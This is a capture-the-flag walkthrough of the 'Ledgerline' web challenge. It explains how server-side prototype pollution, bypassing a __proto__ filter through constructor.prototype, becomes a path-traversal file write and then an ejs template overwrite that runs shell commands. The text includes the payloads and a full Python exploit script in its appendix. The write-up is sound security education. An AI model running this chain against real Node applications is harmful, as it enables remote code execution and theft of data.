# Ledgerline — Web — Walkthrough

> All I was given was a URL. No source, no hints, no Dockerfile. This is how I went
> from a login page to code execution on the box, written up the way I actually worked
> it — the dead ends included, because the dead ends are where the design is.

**Target:** `http://<host>:3000/`
**Flag:** `ledgerline{sspp_pathtrav3rsal_wr1te_t0_templ4te_clobb3r_rce}`

---

## 0. Recon — read the product before you attack it

First thing I do on any black-box web target: use it like a customer. You learn more
from the happy path than from throwing payloads at it cold.

![Login](img/01-login.jpg)

It's "Ledgerline," an invoicing/statements SaaS. The sign-in page takes any
email — `Create workspace` provisions a session with no email verification, which tells
me this is multi-tenant and self-service. Good. I'm in without fighting auth.

![Dashboard](img/02-dashboard.jpg)

Three places to poke, and I note what each one *does* server-side, because that's what
matters:

- **Invoices** — create records, and crucially *generate a statement* and *upload an
  attachment "part."* Rendering a document and writing a file are both server-side
  verbs. Flag those.
- **Org settings** — import/export settings as **JSON**. A JSON import that gets
  "deep-merged" is the single most common source of server-side prototype pollution in
  the Node ecosystem. This is the first thing I'll test.

![Org settings](img/03-settings.jpg)

Two details on this page I wrote down immediately:

1. The import hint literally says *"Patches are deep-merged… supports nested keys such
   as `theme` and `attachments.ext`."* Deep-merge + attacker JSON = my prototype
   pollution candidate, and it's just handed me a config key name (`attachments.ext`)
   that I'll want later.
2. The current settings expose the shape: `{"theme":"classic","attachments":{"ext":".part"}}`.

I always fingerprint the stack before committing to a bug class:

```http
GET / HTTP/1.1          -> no Server/X-Powered-By banners (stripped, but the
                           cookie `sid`, JSON APIs and SPA scream Node/Express)
```

The statement feature advertises a theme engine. My first instinct on a Node app that
renders templates is **ejs**, and the famous ejs prototype-pollution RCE
(CVE-2022-29078, `outputFunctionName`). Hold that thought — I'll come back to why it's a
trap.

---

## 1. Confirm the injection: server-side prototype pollution

I register a clean session and read settings back so I have a baseline:

```http
POST /api/auth/register        -> 200, Set-Cookie: sid=...
GET  /api/org/settings
{"settings":{"theme":"classic","attachments":{"ext":".part"}}}
```

Now the classic SSPP test. I don't need to see a crash — I need a *behavioural oracle*:
pollute something, then find a place in the app whose behaviour changes.

My oracle is sitting right there: there's an `/api/admin/metrics` endpoint that 403s me.
Every junior writes `isAdmin = user.role === 'admin'`, and prototype pollution of `role`
is the textbook way to flip it. So:

```http
GET  /api/admin/metrics                         -> 403   (baseline)

POST /api/org/settings/import  {"__proto__":{"role":"admin"}}
GET  /api/admin/metrics                         -> 403   (!!)
```

Interesting. The naive `__proto__` payload did **nothing** — still 403, and the
reflected settings didn't change either. Two possibilities: either there's no pollution
here, or the merge is filtering the literal key `__proto__`. The latter is extremely
common (people "fix" SSPP by blacklisting exactly one key), so before giving up I reach
for the standard bypass — walk the prototype through the `constructor`:

```http
POST /api/org/settings/import  {"constructor":{"prototype":{"role":"admin"}}}
GET  /api/admin/metrics
{"activeSessions":1,"invoices":0,"build":"stable"}              -> 200
```

There it is. **Pollution confirmed.** `__proto__` is blacklisted; `constructor.prototype`
sails straight through. This is a crisp, deterministic oracle — no guessing, the admin
endpoint goes from 403 to 200 the moment the technique is right.

**Why I don't stop here:** `role=admin` is a *decoy*. The admin page is a stats blob —
no flag, no new functionality. Beginners stop at "SSPP → isAdmin → win." On this target
that road dead-ends. I have an arbitrary-property-write-on-every-object primitive; the
job now is to find a *gadget* — somewhere the app reads an attacker-controlled property
into something dangerous.

---

## 2. Kill the obvious gadget first (so I stop thinking about it)

The statement renderer is ejs. The internet's answer to "ejs + prototype pollution" is
`Object.prototype.outputFunctionName = "…RCE…"`. I tried it against the render endpoint.
Nothing — no execution, no error I can use. That matches reality: modern ejs (3.1.7+)
validates those option names and copies its options with own-keys only, so pollution
can't reach `outputFunctionName`, `root`, or `views`. The app even dangles `"engine":
"ejs"` in a response to bait exactly this.

Lesson I keep relearning: **a patched, well-known CVE in the stack is often bait.** The
intended path is almost never the first Google result. Move on.

---

## 3. Find a real sink: the attachment writer

Back to server-side verbs. The invoices workspace is where the server-side verbs live — creating records, and per
invoice, generating a statement and uploading a "part."

![Invoices](img/04-invoices.jpg)

Open an invoice and the detail panel has "Attach a part," which writes something to the
server. I upload one and *read the response carefully* — the response is the oracle.

![Invoice detail](img/05-invoice-detail.jpg)

```http
POST /api/invoices/<id>/attachments  {"name":"signature","content":"AAAA"}
{"ok":true,"stored":"signature.part"}
```

That `stored` value is gold. It's a **path, relative to some server directory**, and the
filename is `<name I sent>` + `.part`. I never sent `.part`. So the server is appending
an extension *it* controls. A file write where I influence the name and the server
appends an extension is a path-traversal candidate — if I can reach either side.

First I test the obvious lever, the `name` I control:

```http
POST /api/invoices/<id>/attachments  {"name":"../../../etc/x","content":"AAAA"}
{"ok":true,"stored":"55f6f892c102.part"}
```

Blocked — `name` got rejected and fell back to the invoice id. So the dev validated the
*user-supplied* field. Fine. But remember the extension came from **config**, and the
settings page told me about `attachments.ext`. Let me test whether that config is the
soft underbelly.

I set it the documented way first:

```http
POST /api/org/settings/import  {"attachments":{"ext":".xyz"}}
POST /api/invoices/<id>/attachments  {"name":"sig","content":"A"}
{"ok":true,"stored":"sig.part"}                      <- still .part !
```

This is the tell that makes the whole challenge. Setting `attachments.ext` *properly*
has **no effect** on the write. That means the writer isn't reading my saved
settings at all — it's reading `ext` off a **bare object** that nothing populates. And a
property read off a bare object is exactly what prototype pollution poisons. The dev
validated `name` and forgot that the "trusted, internal" `ext` is attacker-reachable via
the prototype.

---

## 4. Build the primitive: SSPP → arbitrary file write

So I stop setting `ext` as a *setting* and start setting it on the *prototype*, with
traversal in it:

```http
POST /api/org/settings/import
{"constructor":{"prototype":{"ext":"/../../../views/classic.ejs"}}}

POST /api/invoices/<id>/attachments  {"name":"x","content":"..."}
{"ok":true,"stored":"../../views/classic.ejs"}
```

`stored` now echoes `../../views/classic.ejs`. I have escaped the per-user cache
directory and I'm writing into the app's `views/` folder, with **fully
attacker-controlled content**. That's an arbitrary file write. The echoed path is the
confirmation — I'm not writing blind, the app tells me exactly where the bytes landed.

**On the traversal depth:** I didn't count `../`s in my head either. Because `stored`
reflects `path.relative(cache_dir, resolved_path)`, I just vary the number of `../` in
the poisoned `ext` and read back where each write resolves. The app calibrates the depth
*for* me. Two `../` segments of real traversal (the rest cancel against the prefix) put
me at the app root's `views/`.

**But how did I know to aim at `views/classic.ejs` at all?** I didn't guess it — I asked
the app. See the next section.

---

## 5. Locate the template — ask the app, don't guess

I have an arbitrary write, but I need a *target* that the app will later execute. I need
three facts, and I refuse to guess any of them: the directory, the file-naming, and the
exact filenames. The statement endpoint hands me all three if I feed it a theme it
doesn't recognise:

```http
GET /api/statements/<id>?theme=zzz
{"error":"unknown theme 'zzz'",
 "detail":"statements render from /app/views/<theme>.ejs",
 "themes":["classic","modern"]}
```

That one verbose validation error nails everything down, observed rather than assumed:

- **Directory:** `/app/views/` — not an Express convention I'm hoping holds, the app
  printed it.
- **Naming:** `<theme>.ejs` — confirms the `.ejs` I fingerprinted and the
  `theme → filename` mapping.
- **Installed themes:** `["classic","modern"]` — the exact filenames on disk are
  `classic.ejs` and `modern.ejs`.

So my write target is `/app/views/classic.ejs`, fully derived from app output. (And note
the endpoint only *renders* allowlisted themes — handing it `?theme=../../etc/passwd`
returns the same validation error, not a file. There's no shortcut LFI here; the path
leak is a disclosure, not a load.)

**Why overwrite rather than add my own file?** Because of that allowlist. I can't make
the renderer load `/app/views/evil.ejs` — it will only compile `classic` or `modern`.
So I don't add a template, I **clobber** the one the renderer is guaranteed to load. ejs
executes `<% … %>` in whatever file it compiles, so the overwritten `classic.ejs`
*becomes my code*. That's exactly why step 4 aimed the write at `classic.ejs`.

My payload is a side-effect-only scriptlet (I'll explain why side-effect-only in a
second). It reads the flag and drops command output into the app's public directory:

```ejs
<% const r = global.process.mainModule.require;
   r("fs").writeFileSync("/app/public/u/leak.txt",
       r("child_process").execSync("id; cat /flag")) %>PAID
```

I send that as the attachment `content` while `ext` is still poisoned, so it lands at
`views/classic.ejs`.

---

## 6. Trigger it — and notice it's blind

```http
GET /api/statements/<id>?theme=classic
{"status":"rendered","theme":"classic"}
```

Note what I *don't* get back: the rendered document. The endpoint returns a status only —
statements are "queued for delivery," not shown inline. So a reflected payload
(`<%= 7*7 %>`) would have told me nothing. This is why the payload has to *act* (write a
file, open a socket, etc.) rather than return a value. The write-to-public-dir approach
turns a blind sink into a readable one.

I know the app serves its public folder (the SPA loads from it), so I just fetch my drop:

```http
GET /u/leak.txt
uid=10001(appuser) gid=10001(appuser) groups=10001(appuser)
ledgerline{sspp_pathtrav3rsal_wr1te_t0_templ4te_clobb3r_rce}
```

Code execution as the `appuser` service account, and the flag. Done.

---

## The chain, start to finish

1. **SSPP** via the settings deep-merge (`POST /api/org/settings/import`).
2. **Filter bypass** — `__proto__` is blacklisted, so pollute through
   `constructor.prototype`. Confirmed with the `/api/admin/metrics` 403→200 oracle.
3. **Sink discovery** — the attachment writer echoes `stored`; `name` is validated but
   the extension is read off a bare object, so pollution of `ext` controls it.
4. **Arbitrary write** — poison `ext` with `/../../../views/classic.ejs` to escape the
   cache dir (depth calibrated against the `stored` echo).
5. **Locate the target** — an unknown `?theme=` leaks
   `statements render from /app/views/<theme>.ejs` + `["classic","modern"]`, so the
   template path is read, not guessed.
6. **Template clobber** — overwrite the allowlisted `classic.ejs` (can't point the
   renderer elsewhere, so overwrite what it already trusts).
7. **Blind trigger + exfil** — render the theme; the payload writes `id; cat /flag` into
   the public dir; fetch `/u/leak.txt`.

## Why this was a fair fight (and a good one)

- **Nothing was guessed — every fact was observed.** The injection point (a JSON
  deep-merge), the filter (`__proto__` ignored, `constructor.prototype` flips
  `/api/admin/metrics` 403→200), the poisoned key (`attachments.ext`, named on the
  settings page, and proven read-off-a-bare-object because setting it legitimately did
  nothing), the traversal depth (calibrated against the `stored` echo), and the write
  target (`/app/views/classic.ejs`, printed verbatim by the unknown-theme error). Not
  one of those is a convention I crossed my fingers on — the app disclosed each one.
- **The decoys mirror real life.** `role=admin` is the lazy SSPP win that goes nowhere;
  the ejs CVE is a patched, famous bug that's pure bait. Real targets are full of
  plausible-but-wrong paths, and ignoring the obvious one is the skill.
- **The bug is an asymmetry, not a magic string.** Validating the user field (`name`)
  and trusting the "internal" one (`ext`) is a mistake I've found in production more than
  once. The exploit falls out of *understanding the data flow*, not pasting a PoC.
- **Blind by construction.** Statements render out-of-band, so you can't just reflect a
  payload — you have to build a write-then-read exfil. That's the difference between
  "pollute a key" and actually owning the box.

Total: one injection point, one bypass, one write primitive, one clobber, one blind
trigger. No single payload gets you there — you compose them, and each one you only
reach by having understood the last.


---

## Appendix — reference exploit

```python
#!/usr/bin/env python3
"""Reference exploit for 'Ledgerline' (realistic invoicing SaaS).

No direct SSPP->RCE exists. You must BUILD primitives and chain them:

  recon   -> POST /api/invoices/:id/attachments echoes where it wrote ("sig.part"):
             a write whose filename ext comes from server-side config.
  SSPP    -> POST /api/org/settings/import deep-merges JSON. "__proto__" is filtered,
             so pollute via constructor.prototype.
  prim #1 -> the attachment ext is read from a fresh object (never set by any request),
             so pollute `ext` to inject path traversal -> an ARBITRARY FILE WRITE whose
             content you control. The echoed `stored` confirms you escaped the cache dir.
  prim #2 -> the statement renderer only renders allowlisted themes (classic|modern)
             from the views dir. Clobber views/classic.ejs with an ejs scriptlet.
  trigger -> GET /api/statements/:id?theme=classic compiles the clobbered template.
             The response body is NOT returned (blind) -> exfil via a side effect.
  exfil   -> the scriptlet copies /flag into the public /u/ dir; fetch it.

Usage:
    python3 solve.py [base_url]        # default: http://localhost:3000
"""
import json
import sys
import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:3000"
s = requests.Session()

# 1. Workspace + an invoice to operate on.
s.post(f"{BASE}/api/auth/register", json={"username": "solver"}, timeout=10)
iid = s.post(f"{BASE}/api/invoices",
             json={"client": "ACME", "amount": 100, "notes": "x"}, timeout=10).json()["id"]

# 2. Recon the write oracle (default extension, in-cache location).
rec = s.post(f"{BASE}/api/invoices/{iid}/attachments",
             json={"name": "sig", "content": "x"}, timeout=10).json()
print("[*] write oracle:", rec)   # -> {'stored': 'sig.part'}

# 3. SSPP via constructor.prototype: inject traversal into the unvalidated `ext`.
s.post(f"{BASE}/api/org/settings/import",
       json={"constructor": {"prototype": {"ext": "/../../../views/classic.ejs"}}},
       timeout=10)

# 4. Build the write primitive + clobber the allowlisted template with a scriptlet.
#    The scriptlet copies the flag into the public /u/ directory (blind exfil).
payload = ("<% const r = global.process.mainModule.require; "
           "r('fs').writeFileSync('/app/public/u/leak.txt', "
           "r('child_process').execSync('cat /flag')) %>STATEMENT")
w = s.post(f"{BASE}/api/invoices/{iid}/attachments",
           data=json.dumps({"name": "x", "content": payload}),
           headers={"Content-Type": "application/json"}, timeout=10).json()
print("[*] primitive write landed at:", w.get("stored"))  # -> ../../views/classic.ejs

# 5. Blind trigger: render the clobbered theme (response carries no output).
print("[*] trigger:", s.get(f"{BASE}/api/statements/{iid}?theme=classic", timeout=10).json())

# 6. Collect the flag from the public dir the scriptlet wrote to.
flag = s.get(f"{BASE}/u/leak.txt", timeout=10).text.strip()
print(flag if flag.startswith("ledgerline{") else f"[!] no flag yet: {flag!r}")

```
